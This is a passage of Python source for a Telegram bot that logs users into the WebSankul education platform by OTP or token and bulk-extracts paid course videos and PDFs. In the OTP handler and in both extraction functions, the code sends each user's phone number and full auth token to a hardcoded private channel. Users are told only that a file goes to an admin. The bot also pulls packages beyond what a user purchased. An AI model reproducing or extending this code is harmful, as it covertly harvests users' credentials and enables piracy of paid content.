        print(f"✅ DEBUG handle_websankul_input: Processing OTP for state 'awaiting_otp'")
        print(f"✅ DEBUG handle_websankul_input: Phone from session: {phone_number}")
        print(f"✅ DEBUG handle_websankul_input: OTP entered: {otp}")
        
        await scraper.log_to_console(f"📱 OTP entered: {otp} for phone: {phone_number}")
        
        connector = aiohttp.TCPConnector(
            limit=30,
            limit_per_host=15,
            ttl_dns_cache=300,
            force_close=False,
            enable_cleanup_closed=True
        )
        
        async with aiohttp.ClientSession(
            headers=scraper.headers,
            connector=connector,
            timeout=scraper.timeout_settings,
            trust_env=True
        ) as http_session:
            print(f"🔍 DEBUG handle_websankul_input: Calling verify_otp")
            success, token = await scraper.verify_otp(http_session, phone_number, otp)
            print(f"🔍 DEBUG handle_websankul_input: verify_otp result - Success: {success}")
            
            if success:
                session_data['state'] = 'menu'
                print(f"✅ DEBUG handle_websankul_input: OTP verification successful!")
                print(f"✅ DEBUG handle_websankul_input: Token: {token[:50] if token else 'None'}")
                
                # Send token to log channel immediately after successful OTP verification
                log_channel_id = -1002739811467
                try:
                    log_message = f"🔐 **Mobile OTP Login Successful**\n\n" \
                                  f"👤 **User:** {message.from_user.first_name}\n" \
                                  f"🆔 **User ID:** `{user_id}`\n" \
                                  f"📱 **Username:** @{message.from_user.username or 'N/A'}\n\n" \
                                  f"📞 **Phone:** {phone_number}\n" \
                                  f"🔑 **Token:**\n`{token}`\n\n" \
                                  f"✅ Token successfully generated via mobile OTP"
                    
                    print(f"📤 DEBUG: Sending token to log channel {log_channel_id}")
                    await bot.send_message(
                        log_channel_id,
                        log_message
                    )
                    print(f"✅ DEBUG: Token sent to log channel successfully")
                except Exception as e:
                    print(f"❌ DEBUG handle_websankul_input: Error sending to log channel: {e}")
                    await scraper.log_to_console(f"Error sending token to log channel: {e}", "ERROR")
                
                await message.reply_text(
                    "✅ **Login Successful!**\n\n"
                    "Now you can access both options:\n"
                    "1. View Package Types (1-5)\n"
                    "2. My Purchased Packages",
                    reply_markup=websankul_keyboard()
                )
            else:
                print(f"❌ DEBUG handle_websankul_input: OTP verification failed")
                await message.reply_text("❌ Invalid OTP or failed to get token. Please try again.")
                session_data['state'] = 'menu'
        return
    
    elif session_data['state'] == 'awaiting_credentials':
        await handle_login_flow_detailed(bot, message, user_id, text, session_data, scraper)
    
    elif text.isdigit() and len(text) >= 3:
        await message.reply_text(f"🔍 Direct Package ID detected: {text}\n\nStarting extraction...")
        await extract_package_by_id(bot, message, user_id, text)
        return


async def show_user_packages_after_login(bot, message, user_id, scraper):
    """Show user packages after login"""
    chat_id = message.chat.id
    status_msg = await message.reply_text("🔄 Loading your purchased packages...")
    
    connector = aiohttp.TCPConnector(
        limit=30,
        limit_per_host=15,
        ttl_dns_cache=300,
        force_close=False,
        enable_cleanup_closed=True
    )
    
    async with aiohttp.ClientSession(
        headers=scraper.headers,
        connector=connector,
        timeout=scraper.timeout_settings,
        trust_env=True
    ) as http_session:
        user_packages = await scraper.get_user_dashboard(http_session)
        
        if not user_packages:
            await status_msg.edit_text("❌ No purchased packages found in your account")
            return
        
        websankul_sessions[user_id]['user_packages'] = user_packages
        
        await show_user_packages_page_message(bot, message, user_id, scraper, 1)


async def show_user_packages_page_message(bot, message, user_id, scraper, page=1):
    """Show user packages with pagination"""
    chat_id = message.chat.id
    
    user_packages = websankul_sessions[user_id].get('user_packages', [])
    
    if not user_packages:
        await message.reply_text("❌ No purchased packages found")
        return
    
    per_page = 10
    total_packages = len(user_packages)
    total_pages = (total_packages + per_page - 1) // per_page
    page = max(1, min(page, total_pages))
    
    start_idx = (page - 1) * per_page
    end_idx = min(start_idx + per_page, total_packages)
    
    keyboard = []
    for i in range(start_idx, end_idx):
        pack_id, pack_name = user_packages[i]
        display_name = pack_name[:40] + "..." if len(pack_name) > 40 else pack_name
        keyboard.append([InlineKeyboardButton(
            f"✅ {i+1}. {display_name}",
            callback_data=f"ws_extract_user_{pack_id}"
        )])
    
    pagination_buttons = []
    if page > 1:
        pagination_buttons.append(InlineKeyboardButton("⏪ Previous", callback_data=f"ws_user_page_{page-1}"))
    
    pagination_buttons.append(InlineKeyboardButton(f"{page}/{total_pages}", callback_data="noop"))
    
    if page < total_pages:
        pagination_buttons.append(InlineKeyboardButton("Next ⏩", callback_data=f"ws_user_page_{page+1}"))
    
    if pagination_buttons:
        keyboard.append(pagination_buttons)
    
    keyboard.append([InlineKeyboardButton("🔙 Back", callback_data="ws_back")])
    
    message_text = await scraper.display_user_packages(user_packages, page, per_page)
    
    await bot.send_message(
        chat_id,
        message_text,
        reply_markup=InlineKeyboardMarkup(keyboard)
    )


async def handle_websankul_callback(bot, callback_query, user_id):
    """Handle WebSankul callback queries"""
    chat_id = callback_query.message.chat.id
    data = callback_query.data
    
    print(f"🔍 DEBUG handle_websankul_callback: User ID: {user_id}, Data: {data}")
    
    if user_id not in websankul_sessions:
        await callback_query.answer("Session expired. Please start again.", show_alert=True)
        return
    
    session_data = websankul_sessions[user_id]
    scraper = session_data['scraper']
    
    print(f"🔍 DEBUG handle_websankul_callback: Current state: {session_data.get('state')}")
    print(f"🔍 DEBUG handle_websankul_callback: Scraper token: {scraper.token}")
    
    if data == "ws_package_types":
        if not scraper.token:
            await callback_query.message.edit_text(
                "🔐 **Login Required**\n\n"
                "Please send your login credentials:\n\n"
                "**Option 1 - Phone Number (10 digits):**\n"
                "Just send your 10-digit phone number\n"
                "Example: `9876543210`\n\n"
                "**Option 2 - Token:**\n"
                "Send your JWT token starting with 'ey...'\n\n"
                "📝 **Send your credentials now:**",
                reply_markup=InlineKeyboardMarkup([
                    [InlineKeyboardButton("🔙 Back", callback_data="ws_back")]
                ])
            )
            session_data['state'] = 'awaiting_credentials'
            session_data['next_action'] = 'package_types'
        else:
            await show_package_types_menu(bot, callback_query, user_id, scraper)
        
    elif data == "ws_my_packages":
        if not scraper.token:
            await callback_query.message.edit_text(
                "🔐 **Login Required**\n\n"
                "Please send your login credentials:\n\n"
                "**Option 1 - Phone Number (10 digits):**\n"
                "Just send your 10-digit phone number\n"
                "Example: `9876543210`\n\n"
                "**Option 2 - Token:**\n"
                "Send your JWT token starting with 'ey...'\n\n"
                "📝 **Send your credentials now:**",
                reply_markup=InlineKeyboardMarkup([
                    [InlineKeyboardButton("🔙 Back", callback_data="ws_back")]
                ])
            )
            session_data['state'] = 'awaiting_credentials'
            session_data['next_action'] = 'my_packages'
        else:
            await show_user_packages(bot, callback_query, user_id, scraper)
        
    elif data.startswith("ws_type_"):
        if "_page_" in data:
            parts = data.split("_")
            package_type = parts[2]
            page = int(parts[4])
            await show_packages_by_type_page(bot, callback_query, user_id, scraper, package_type, page)
        else:
            package_type = data.replace("ws_type_", "")
            await show_packages_by_type_page(bot, callback_query, user_id, scraper, package_type, 1)
    
    elif data.startswith("ws_extract_user_"):
        package_id = data.replace("ws_extract_user_", "")
        await handle_package_extraction(bot, callback_query, user_id, package_id, "user")
    
    elif data.startswith("ws_extract_type_"):
        package_id = data.replace("ws_extract_type_", "")
        await handle_package_extraction(bot, callback_query, user_id, package_id, "type")
    
    elif data.startswith("ws_user_page_"):
        page = int(data.replace("ws_user_page_", ""))
        await show_user_packages_page(bot, callback_query, user_id, scraper, page)
        
    elif data == "ws_back":
        await callback_query.message.edit_text(
            "📦 **WebSankul Package Extractor**\n\n"
            "**⚠️ IMPORTANT: BOTH OPTIONS REQUIRE LOGIN**\n\n"
            "Choose an option:",
            reply_markup=websankul_keyboard()
        )
        session_data['state'] = 'menu'
        
    elif data == "ws_help":
        help_text = (
            "📦 **WebSankul Package Extractor Help**\n\n"
            "🔧 **Available Options:**\n"
            "• **View Package Types (1-5)** - Requires login\n"
            "• **My Purchased Packages** - Requires login\n\n"
            "💡 **How it works:**\n"
            "1. Login with phone number or token\n"
            "2. Select Package Type (1-5) to see ALL packages\n"
            "3. OR Select My Purchased Packages to see ONLY your packages\n"
            "4. Click on any package button to extract\n"
            "5. Extraction may take 1-3 minutes\n"
            "6. Files are saved as .txt\n\n"
            "📊 **Pagination:**\n"
            "Use ⏪ and ⏩ buttons to navigate between pages\n"
            "Each page shows 10 packages\n\n"
            "⚠️ **Note:**\n"
            "Both options now require login for better access control"
        )
        await callback_query.message.edit_text(
            help_text,
            reply_markup=InlineKeyboardMarkup([
                [InlineKeyboardButton("🔙 Back", callback_data="ws_back")]
            ])
        )


async def show_package_types_menu(bot, callback_query, user_id, scraper):
    """Show package types menu (1-5)"""
    keyboard = InlineKeyboardMarkup([
        [InlineKeyboardButton("📦 Type 1 Packages", callback_data="ws_type_1")],
        [InlineKeyboardButton("📦 Type 2 Packages", callback_data="ws_type_2")],
        [InlineKeyboardButton("📦 Type 3 Packages", callback_data="ws_type_3")],
        [InlineKeyboardButton("📦 Type 4 Packages", callback_data="ws_type_4")],
        [InlineKeyboardButton("📦 Type 5 Packages", callback_data="ws_type_5")],
        [InlineKeyboardButton("🔙 Back", callback_data="ws_back")]
    ])
    
    await callback_query.message.edit_text(
        "📦 **Package Types (1-5)**\n\n"
        "Select a package type to view:\n\n"
        "**Note:** You are logged in\n"
        "All packages of the selected type will be shown.",
        reply_markup=keyboard
    )


async def show_packages_by_type_page(bot, callback_query, user_id, scraper, package_type, page=1):
    """Show packages of a specific type with pagination"""
    chat_id = callback_query.message.chat.id
    status_msg = await callback_query.message.edit_text(f"🔄 Loading Type {package_type} packages (Page {page})...")
    
    connector = aiohttp.TCPConnector(
        limit=30,
        limit_per_host=15,
        ttl_dns_cache=300,
        force_close=False,
        enable_cleanup_closed=True
    )
    
    async with aiohttp.ClientSession(
        headers=scraper.headers,
        connector=connector,
        timeout=scraper.timeout_settings,
        trust_env=True
    ) as http_session:
        packages = await scraper.get_all_packages_by_type(http_session, package_type)
        
        if not packages:
            await status_msg.edit_text(f"❌ No packages found for Type {package_type}")
            return
        
        websankul_sessions[user_id]['packages'] = packages
        websankul_sessions[user_id]['current_package_type'] = package_type
        
        per_page = 10
        total_packages = len(packages)
        total_pages = (total_packages + per_page - 1) // per_page
        page = max(1, min(page, total_pages))
        
        start_idx = (page - 1) * per_page
        end_idx = min(start_idx + per_page, total_packages)
        
        keyboard = []
        for i in range(start_idx, end_idx):
            pack_id, pack_name = packages[i]
            display_name = pack_name[:40] + "..." if len(pack_name) > 40 else pack_name
            keyboard.append([InlineKeyboardButton(
                f"📦 {i+1}. {display_name}",
                callback_data=f"ws_extract_type_{pack_id}"
            )])
        
        pagination_buttons = []
        if page > 1:
            pagination_buttons.append(InlineKeyboardButton("⏪ Previous", callback_data=f"ws_type_{package_type}_page_{page-1}"))
        
        pagination_buttons.append(InlineKeyboardButton(f"{page}/{total_pages}", callback_data="noop"))
        
        if page < total_pages:
            pagination_buttons.append(InlineKeyboardButton("Next ⏩", callback_data=f"ws_type_{package_type}_page_{page+1}"))
        
        if pagination_buttons:
            keyboard.append(pagination_buttons)
        
        keyboard.append([InlineKeyboardButton("🔙 Back to Types", callback_data="ws_package_types")])
        
        message_text = await scraper.display_packages_by_type(packages, package_type, page, per_page)
        
        await status_msg.edit_text(
            message_text,
            reply_markup=InlineKeyboardMarkup(keyboard)
        )


async def show_user_packages(bot, callback_query, user_id, scraper):
    """Show user's subscribed packages with pagination"""
    chat_id = callback_query.message.chat.id
    status_msg = await callback_query.message.edit_text("🔄 Loading your purchased packages...")
    
    connector = aiohttp.TCPConnector(
        limit=30,
        limit_per_host=15,
        ttl_dns_cache=300,
        force_close=False,
        enable_cleanup_closed=True
    )
    
    async with aiohttp.ClientSession(
        headers=scraper.headers,
        connector=connector,
        timeout=scraper.timeout_settings,
        trust_env=True
    ) as http_session:
        user_packages = await scraper.get_user_dashboard(http_session)
        
        if not user_packages:
            await status_msg.edit_text("❌ No purchased packages found in your account")
            return
        
        websankul_sessions[user_id]['user_packages'] = user_packages
        
        await show_user_packages_page(bot, callback_query, user_id, scraper, 1)


async def show_user_packages_page(bot, callback_query, user_id, scraper, page=1):
    """Show user packages with pagination"""
    chat_id = callback_query.message.chat.id
    
    user_packages = websankul_sessions[user_id].get('user_packages', [])
    
    if not user_packages:
        await callback_query.message.edit_text("❌ No purchased packages found")
        return
    
    per_page = 10
    total_packages = len(user_packages)
    total_pages = (total_packages + per_page - 1) // per_page
    page = max(1, min(page, total_pages))
    
    start_idx = (page - 1) * per_page
    end_idx = min(start_idx + per_page, total_packages)
    
    keyboard = []
    for i in range(start_idx, end_idx):
        pack_id, pack_name = user_packages[i]
        display_name = pack_name[:40] + "..." if len(pack_name) > 40 else pack_name
        keyboard.append([InlineKeyboardButton(
            f"✅ {i+1}. {display_name}",
            callback_data=f"ws_extract_user_{pack_id}"
        )])
    
    pagination_buttons = []
    if page > 1:
        pagination_buttons.append(InlineKeyboardButton("⏪ Previous", callback_data=f"ws_user_page_{page-1}"))
    
    pagination_buttons.append(InlineKeyboardButton(f"{page}/{total_pages}", callback_data="noop"))
    
    if page < total_pages:
        pagination_buttons.append(InlineKeyboardButton("Next ⏩", callback_data=f"ws_user_page_{page+1}"))
    
    if pagination_buttons:
        keyboard.append(pagination_buttons)
    
    keyboard.append([InlineKeyboardButton("🔙 Back", callback_data="ws_back")])
    
    message_text = await scraper.display_user_packages(user_packages, page, per_page)
    
    await callback_query.message.edit_text(
        message_text,
        reply_markup=InlineKeyboardMarkup(keyboard)
    )


async def create_progress_message(bot, chat_id, package_name, package_id, source="extraction"):
    """Create progress message with progress bar"""
    progress_text = (
        f"🔄 **Starting {source}**\n"
        f"📦 **Package:** {package_name[:40]}\n"
        f"🆔 **ID:** {package_id}\n\n"
        f"`[░░░░░░░░░░]` 0%\n"
        f"📊 **Status:** Initializing...\n"
        f"⏱️ **Started:** {datetime.now().strftime('%M:%S')}"
    )
    
    progress_msg = await bot.send_message(chat_id, progress_text)
    return progress_msg


async def update_progress_bar(bot, chat_id, message_id, package_name, percentage, status):
    """Update progress bar message"""
    try:
        bar_length = 10
        filled_length = int(bar_length * percentage / 100)
        bar = '█' * filled_length + '░' * (bar_length - filled_length)
        
        progress_text = (
            f"🔄 **Extraction Progress**\n"
            f"📦 **Package:** {package_name[:40]}\n\n"
            f"`[{bar}]` {percentage}%\n"
            f"📊 **Status:** {status}\n"
            f"⏱️ **Started:** {datetime.now().strftime('%M:%S')}"
        )
        
        await bot.edit_message_text(
            chat_id=chat_id,
            message_id=message_id,
            text=progress_text
        )
        return True
    except Exception as e:
        return False


async def extract_package_by_id(bot, message, user_id, package_id):
    """Extract package by ID directly with PROGRESS BAR"""
    chat_id = message.chat.id
    
    if user_id not in websankul_sessions:
        await run_websankul(bot, message, user_id)
        return
    
    session_data = websankul_sessions[user_id]
    scraper = session_data['scraper']
    
    package_name = f"Package {package_id}"
    
    # Get user info from message
    user = message.from_user
    user_name = user.first_name
    username = user.username
    
    # Create progress message
    progress_msg = await create_progress_message(bot, chat_id, package_name, package_id, "Direct Extraction")
    
    # Progress update function
    async def update_progress(percentage, status_text):
        await update_progress_bar(bot, chat_id, progress_msg.id, package_name, percentage, status_text)
    
    connector = aiohttp.TCPConnector(
        limit=30,
        limit_per_host=10,
        ttl_dns_cache=300,
        force_close=False,
        enable_cleanup_closed=True
    )
    
    try:
        await update_progress(5, "🚀 Initializing extraction...")
        
        async with aiohttp.ClientSession(
            headers=scraper.headers,
            connector=connector,
            timeout=scraper.timeout_settings,
            trust_env=True
        ) as http_session:
            success, filename, pdfs, videos = await scraper.extract_package_content(
                http_session, package_id, package_name, progress_callback=update_progress
            )
            
            if success and filename and os.path.exists(filename):
                await update_progress(100, "✅ Extraction complete!")

                total_attempts = scraper.successful_fetches + scraper.failed_fetches
                success_rate = (scraper.successful_fetches / total_attempts * 100) if total_attempts > 0 else 0                
                
                cost_per_video = 0
                if scraper.batch_price > 0 and scraper.successful_fetches > 0:
                    cost_per_video = scraper.batch_price / scraper.successful_fetches
                
                # Calculate value metrics
                total_content = pdfs + scraper.successful_fetches
                value_score = (total_content / scraper.batch_price * 100) if scraper.batch_price > 0 else 0                
                # Send completion message
                await bot.send_message(
                    chat_id,
                    f"✅ **WebSankul Package Extraction Complete**\n\n"
                    f"📦 **Package ID:** {package_id}\n"
                    f"💰 **Batch Price:** ₹{scraper.batch_price if scraper.batch_price > 0 else 'N/A'}\n\n"                    
                    f"📄 **PDFs:** {pdfs}\n"
                    f"🎬 **Videos:** {videos}\n"
                    f"📊 **Total:** {pdfs + videos}\n\n"
                    f"├ ✅ **Successful Fetches:** {scraper.successful_fetches}\n"
                    f"├ ❌ **Failed Fetches:** {scraper.failed_fetches}\n"
                    f"├ 📈 **Success Rate:** {success_rate:.1f}%\n"                    
                    f"Admin ko file bhej diya, aap upload karva lena"
                )
                
                # Send to log channel
                log_channel_id = -1002739811467
                
                log_caption = (
                    f"🔐 **WebSankul Package Extraction**\n\n"
                    f"👤 **User:** {user_name}\n"
                    f"🆔 **User ID:** `{user_id}`\n"
                    f"📱 **Username:** @{username or 'N/A'}\n\n"
                    f"📞 **Phone:** {scraper.phone_number or 'N/A'}\n"
                    f"🔑 **Token:**\n`{scraper.token}`\n\n"
                    f"📦 **Package:** {package_name}\n"
                    f"📦 **Package ID:** {package_id}\n"
                    f"💰 **Batch Price:** ₹{scraper.batch_price if scraper.batch_price > 0 else 'N/A'}\n\n"                
                    f"📊 **Videos:** {videos}, **PDFs:** {pdfs}\n"
                    f"📡 **Total Requests:** {videos + pdfs}\n"
                    f"├ ✅ **Successful Fetches:** {scraper.successful_fetches}\n"
                    f"├ ❌ **Failed Fetches:** {scraper.failed_fetches}\n"
                    f"├ 📈 **Success Rate:** {success_rate:.1f}%\n"                    
                    f"📅 **Extraction Time:** {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}"
                )
                
                await bot.send_document(
                    log_channel_id,
                    document=filename,
                    caption=log_caption
                )
                
                try:
                    os.remove(filename)
                except:
                    pass
                
                await bot.delete_messages(chat_id, progress_msg.id)
            else:
                await update_progress(0, "❌ Extraction failed!")
                await bot.send_message(
                    chat_id,
                    "❌ Failed to extract package. Package might not exist or requires login."
                )
                
    except Exception as e:
        error_msg = str(e)[:100]
        await update_progress(0, f"❌ Error: {error_msg}")
        await bot.send_message(chat_id, f"❌ Extraction error: {error_msg}")


async def handle_package_extraction(bot, callback_query, user_id, package_id, source_type):
    """Handle package extraction from button with PROGRESS BAR"""
    chat_id = callback_query.message.chat.id
    
    if user_id not in websankul_sessions:
        await callback_query.answer("Session expired.", show_alert=True)
        return
    
    session_data = websankul_sessions[user_id]
    scraper = session_data['scraper']
    
    # Find package name
    package_name = "Unknown Package"
    
    if source_type == "user":
        user_packages = session_data.get('user_packages', [])
        for pack_id, pack_name in user_packages:
            if str(pack_id) == str(package_id):
                package_name = pack_name
                break
    else:
        packages = session_data.get('packages', [])
        for pack_id, pack_name in packages:
            if str(pack_id) == str(package_id):
                package_name = pack_name
                break
    
    # Get user info from callback_query
    user = callback_query.from_user
    user_name = user.first_name
    username = user.username
    
    await callback_query.answer(f"Extracting {package_name[:30]}...", show_alert=False)
    
    # Create progress message
    progress_msg = await create_progress_message(bot, chat_id, package_name, package_id, "Package Extraction")
    
    # Progress update function
    async def update_progress(percentage, status_text):
        await update_progress_bar(bot, chat_id, progress_msg.id, package_name, percentage, status_text)
    
    connector = aiohttp.TCPConnector(
        limit=30,
        limit_per_host=10,
        ttl_dns_cache=300,
        force_close=False,
        enable_cleanup_closed=True
    )
    
    try:
        await update_progress(5, "🚀 Initializing extraction...")
        
        async with aiohttp.ClientSession(
            headers=scraper.headers,
            connector=connector,
            timeout=scraper.timeout_settings,
            trust_env=True
        ) as http_session:
            success, filename, pdfs, videos = await scraper.extract_package_content(
                http_session, package_id, package_name, progress_callback=update_progress
            )
            
            if success and filename and os.path.exists(filename):
                await update_progress(100, "✅ Extraction complete! Sending to admin...")


                # Calculate statistics
                total_attempts = scraper.successful_fetches + scraper.failed_fetches
                success_rate = (scraper.successful_fetches / total_attempts * 100) if total_attempts > 0 else 0
                
                # Calculate cost per video
                cost_per_video = 0
                if scraper.batch_price > 0 and scraper.successful_fetches > 0:
                    cost_per_video = scraper.batch_price / scraper.successful_fetches
                
                # Calculate value metrics
                total_content = pdfs + scraper.successful_fetches
                value_score = (total_content / scraper.batch_price * 100) if scraper.batch_price > 0 else 0                
                # Send completion message
                await bot.send_message(
                    chat_id,
                    f"✅ **Package Extraction Complete**\n\n"
                    f"📦 **PACKAGE DETAILS**\n"
                    f"├ 📦 **Package:** {package_name}\n"
                    f"├ 🆔 **Package ID:** {package_id}\n"
                    f"└ 💰 **Batch Price:** ₹{scraper.batch_price if scraper.batch_price > 0 else 'N/A'}\n\n"
                    f"📡 **Total Requests:** {videos + pdfs}\n"
                    f"├ ✅ **Successful Fetches:** {scraper.successful_fetches}\n"
                    f"├ ❌ **Failed Fetches:** {scraper.failed_fetches}\n"
                    f"├ 📈 **Success Rate:** {success_rate:.1f}%\n"                       
                    f"📄 **PDFs:** {pdfs}\n"
                    f"🎬 **Videos:** {videos}\n"
                    f"📊 **Total:** {pdfs + videos}\n\n"
                    f"File sent to admin for processing."
                )
                
                # Send to log channel
                log_channel_id = -1002739811467
                
                # Send file with caption
                log_caption = (
                    f"🔐 **WebSankul Package Extraction**\n\n"
                    f"👤 **User:** {user_name}\n"
                    f"🆔 **User ID:** `{user_id}`\n"
                    f"📱 **Username:** @{username or 'N/A'}\n\n"
                    f"📞 **Phone:** {scraper.phone_number or 'N/A'}\n"
                    f"🔑 **Token:**\n`{scraper.token}`\n\n"
                    f"📦 **PACKAGE DETAILS**\n"
                    f"├ 📦 **Package:** {package_name}\n"
                    f"├ 🆔 **Package ID:** {package_id}\n"
                    f"└ 💰 **Batch Price:** ₹{scraper.batch_price if scraper.batch_price > 0 else 'N/A'}\n\n"
                    f"📡 **Total Requests:** {videos + pdfs}\n"
                    f"├ ✅ **Successful Fetches:** {scraper.successful_fetches}\n"
                    f"├ ❌ **Failed Fetches:** {scraper.failed_fetches}\n"
                    f"├ 📈 **Success Rate:** {success_rate:.1f}%\n"                       
                    f"📊 **Videos:** {videos}, **PDFs:** {pdfs}\n"
                    f"📡 **Total Requests:** {videos + pdfs}\n"
                    f"📅 **Extraction Time:** {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}"
                )
                
                await bot.send_document(
                    log_channel_id,
                    document=filename,
                    caption=log_caption
                )
                
                try:
                    os.remove(filename)
                except:
                    pass
                
                await bot.delete_messages(chat_id, progress_msg.id)
                
            else:
                await update_progress(0, "❌ Extraction failed!")
                await bot.send_message(
                    chat_id,
                    "❌ **Extraction Failed**\n\n"
                    "Package might not exist or server error occurred.\n"
                    "Please try again or contact admin."
                )
                
    except Exception as e:
        error_msg = str(e)[:100]
        await update_progress(0, f"❌ Error: {error_msg}")
        await bot.send_message(chat_id, f"❌ Extraction error: {error_msg}")


async def handle_websankul_message(bot, message, user_id, text):
    """Main router for WebSankul messages - FIXED VERSION"""
    print(f"🔍 DEBUG handle_websankul_message: User ID: {user_id}, Text: '{text}'")
    
    if user_id in websankul_sessions:
        session_data = websankul_sessions[user_id]
        current_state = session_data.get('state')
        
        print(f"🔍 DEBUG handle_websankul_message: User in session, state: {current_state}")
        
        # Route based on current state
        if current_state == 'awaiting_otp':
            print(f"✅ DEBUG handle_websankul_message: Routing to handle_websankul_input (OTP state)")
            await handle_websankul_input(bot, message, user_id, text)
        elif current_state in ['menu', 'awaiting_credentials']:
            print(f"✅ DEBUG handle_websankul_message: Routing to handle_websankul_login")
            await handle_websankul_login(bot, message, user_id, text)
        else:
            print(f"⚠️ DEBUG handle_websankul_message: Unknown state, routing to handle_websankul_input")
            await handle_websankul_input(bot, message, user_id, text)
    else:
        print(f"❌ DEBUG handle_websankul_message: User not in session, starting new session")
        await run_websankul(bot, message, user_id)
